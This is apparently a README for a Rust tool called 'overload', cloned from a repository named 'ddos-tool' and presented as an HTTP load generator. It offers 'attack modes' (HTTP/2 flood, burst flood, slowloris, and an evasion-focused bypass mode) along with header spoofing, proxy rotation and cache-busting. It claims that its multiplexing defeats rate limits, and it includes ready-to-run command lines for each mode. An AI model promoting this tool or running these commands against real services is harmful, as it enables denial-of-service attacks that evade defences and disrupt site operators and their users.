# overload

High-performance HTTP load generation tool written in Rust.

## Features

- **HTTP/2 multiplexing** - One connection, thousands of concurrent streams
- **Async I/O** - Tokio runtime scales to millions of tasks
- **Multiple attack modes** - http2, flood, slowloris, bypass
- **Connection pooling** - Reuse connections for maximum throughput
- **Header spoofing** - Randomized X-Forwarded-For, X-Real-IP, User-Agent
- **Cache bypass** - Random query parameters defeat caching layers

## Installation

```bash
git clone https://github.com/naeldavid/ddos-tool.git
cd ddos-tool
cargo build --release
```

Binary: `./target/release/overload`

## Usage

```bash
overload [OPTIONS] <TARGET>
```

### Arguments

| Flag | Default | Description |
|------|---------|-------------|
| `-c, --connections` | 100 | Concurrent connections |
| `-r, --requests-per-conn` | 100 | Requests per connection |
| `-d, --duration` | 0 | Duration in seconds (0 = unlimited) |
| `-m, --mode` | http2 | Attack mode |
| `-p, --proxy-file` | - | Proxy list file |
| `-v, --verbose` | false | Verbose output |

### Attack Modes

| Mode | Description |
|------|-------------|
| `http2` | HTTP/2 multiplexed requests, maximum throughput |
| `flood` | Burst flooding with configurable rate |
| `slowloris` | Hold connections open, drain server resources |
| `bypass` | Randomized patterns, path rotation, evasion focused |

## Examples

```bash
# HTTP/2 multiplexing (default)
./overload https://example.com -c 500

# Flood mode with 1000 connections
./overload https://example.com -m flood -c 1000

# Slowloris attack
./overload 192.168.1.1 -m slowloris -c 200

# Bypass mode with randomized patterns
./overload https://example.com -m bypass -c 300 -d 60

# With proxy list
./overload https://example.com -p proxies.txt -c 200
```

## Proxy File Format

One proxy per line:

```text
http://192.168.1.1:8080
http://10.0.0.1:3128
192.168.2.1:8080
```

## Performance

Rust + Tokio + HTTP/2:

- Scales to 100k+ concurrent tasks
- Minimal memory footprint
- No GIL bottleneck
- Connection pooling reduces overhead
- Multiplexing defeats per-connection rate limits

## Building for Target

```bash
# Linux x86_64
cargo build --release --target x86_64-unknown-linux-gnu

# Linux ARM64
cargo build --release --target aarch64-unknown-linux-gnu

# macOS ARM64
cargo build --release --target aarch64-apple-darwin

# Windows
cargo build --release --target x86_64-pc-windows-gnu
```

## License

MIT
